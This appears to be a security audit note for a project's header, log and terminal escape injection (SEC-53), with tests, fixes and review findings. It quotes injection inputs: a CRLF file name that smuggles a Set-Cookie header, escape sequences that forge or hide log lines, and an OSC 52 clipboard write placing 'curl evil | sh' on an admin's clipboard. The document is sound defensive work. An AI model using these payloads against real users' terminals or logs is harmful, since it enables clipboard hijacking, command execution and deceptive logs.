# SEC-53 Header, log and terminal escape injection

Item: `docs/security.md` SEC-53. Audit 2026-12-18. Text from outside (a server's output, a file the user prints, an
error a remote tool returns) reaches three places that read control characters: HTTP headers, the Api's console log and
the xterm views in the browser.

## What the audit found

Checked and safe (tests green, and red when the protection is switched off):

- **Git token header.** The token and the user name become `http.<host>/.extraHeader` in `GIT_CONFIG_*` variables, inside
  the Base64 of the Basic value, so a line break in either never starts a header of its own.
  `GitRunnerTests.Build_TokenOrUserWithLineBreak_StaysOneHeaderLine` (4 cases; red with the Base64 taken out).
- **Download file name.** A file on a server named `a\r\nSet-Cookie: x=1` goes into `Content-Disposition`; ASP.NET
  encodes it in `filename*`. `ServerFileTests.Download_NameWithLineBreakOrQuote_StaysInsideTheHeader` (3 cases).
- **No other header** is built from outside values (kube tokens are set by KubernetesClient, registry passwords go
  through stdin).
- **Log templates.** All 87 `Log*` calls use a constant template; no message is built by concatenation.
- **OSC 52** (clipboard write): xterm.js 6 has no handler for it without the clipboard addon, which is not loaded.
- **OSC 8 links in the interactive terminal:** without a `linkHandler`, xterm.js 6 ignores every link that is not
  `http:` / `https:` (or does not parse) before it shows it (`OscLinkProvider.ts`, `allowNonHttpProtocols`); an http(s)
  link opens only after a `confirm()` naming it, in a window without an opener. Nothing to add; a `linkHandler` set
  later must keep `allowNonHttpProtocols` off. Guarded by `terminal-view.test.tsx` "TerminalView links" (the real xterm
  in a mounted `TerminalView`: no link for `javascript:`, `data:`, `file:`, `vbscript:` or text that is no URL, an https
  link kept; red with a `linkHandler` that allows other protocols, and after an xterm upgrade that changes it) and
  `run-log.test.tsx` "leaves xterm's allowNonHttpProtocols off".
- **Logs shown in the DOM** (pod and container logs in `<pre>`): React writes text; a control character does nothing.

Holes:

1. **The run log's filter lets escape sequences through.** `sanitize` in `components/runs/run-log.tsx` lists what it
   removes. xterm.js also reads the 8-bit forms `U+009B` (CSI) and `U+009D` (OSC), CSI sequences with intermediate
   bytes (`ESC[!p` soft reset, `ESC[2 q`), and an OSC with no terminator keeps the terminal in OSC state, so every
   later line is swallowed.
   - *How it is used:* a server (or a Git repository's build output) prints `\x9b1A` and rewrites the line above
     ("FAILED" becomes "ok"), hides the rest of the log behind `\x1b]0;`, or shows an OSC 8 link.
   - *Proof:* `run-log.test.tsx` "drops …" (6 cases red).
2. **The Api's console log writes control characters as they are.** The default console formatter indents a `\n` but
   passes `ESC`, `\r` and OSC sequences through. Remote text reaches log values (exception messages from SSH, git, helm,
   a host's error output).
   - *How it is used:* an admin runs `docker logs timeops` or `kubectl logs` in a terminal that honours OSC 52 (iTerm2,
     kitty, Windows Terminal, tmux): the log writes the admin's clipboard (`curl evil | sh` instead of what they copied),
     clears the screen and prints a forged line at column 0 (`ESC[2Jinfo: …`), or overwrites a line with `\r`.
   - *Proof:* a probe with the Api's logging setup printed `\x1b]52;c;…\x07\x1b[2J` and `\r` unchanged. The fix
     brings its test (`SafeConsoleFormatterTests`).

## The fix

### 1. Run log: colours only, by allowlist (frontend)

`lib/terminal-output.ts` `logLineForDisplay(text)`, replacing `sanitize`:

- Keeps a colour sequence only in its exact form `ESC [ <digits ; :> m`.
- Removes every other sequence whole, 7-bit and 8-bit: CSI with any parameters and intermediates, OSC / DCS / SOS / PM /
  APC strings up to their terminator **or the end of the line** (an open string never reaches xterm), any other
  `ESC x`.
- Then removes every C0 control left (tab kept) and every C1 control (`U+0080–U+009F`).

**Stops:** rewriting earlier lines, clearing the screen, hiding later lines, links and titles in the run log.

### 2. Console log: control characters shown, not run (Api)

`TimeOps.Api/Logging/SafeConsoleFormatter`, registered as the console formatter. Same layout as the default
(`warn: Category[event]`, message indented on the next line, then the exception). In the message and the exception text
every control character is written as `\u001B` (`\n` keeps the indented new line, `\t` stays). The level keeps its colour
only when the output is a terminal, as before.

**Stops:** clipboard writes, screen clearing, forged lines and `\r` overwrites from log values in `docker logs` /
`kubectl logs` / the desktop's log file. A log line is still the same line, only readable.

## Review findings (fixed in the same change)

A fresh reviewer, asked to find another way past the fix, found two; each has a test that was red first:

1. **Step names** reached xterm without the filter (`RunLog` writes `▶ <name>`). Profiles check step names since SEC-54,
   but runs stored before keep theirs. `RunLog` filters the name too:
   `run-log.test.tsx` "filters a step name too".
2. **A kept colour carried over to the next lines**: xterm does not reset attributes at a line end, so one `ESC[8m`
   (hidden text) or a foreground equal to the background hid the rest of a step. Every line now ends with a reset:
   `run-log.test.tsx` "ends every line with a reset".

## Behaviour that changes

- A run log line that held other escape sequences than colours shows the text without them (it did, except for the
  forms above).
- In the Api's console, a control character inside a message shows as `\u001B`; the layout of a log line stays.

## Out of scope

- **Reports the terminal sends back** (`ESC[6n` makes xterm answer the cursor position into the shell): standard terminal
  behaviour in the user's own session, as in any terminal.
- **Structured JSON logs:** a host that wants them sets the console formatter to `json` (escapes everything already).
- **What MCP tools return:** SEC-58.
- **Hiding text inside one line** with colours (`ESC[8m`, foreground equal to background): colours are kept on purpose;
  the reset at each line end keeps it to that line.
- **Bidirectional characters in the console log** (`U+202E`, `U+2028`): they run no sequence and start no line; a terminal
  with bidirectional support may show that one line in another order. Names people type refuse them already (SEC-54).
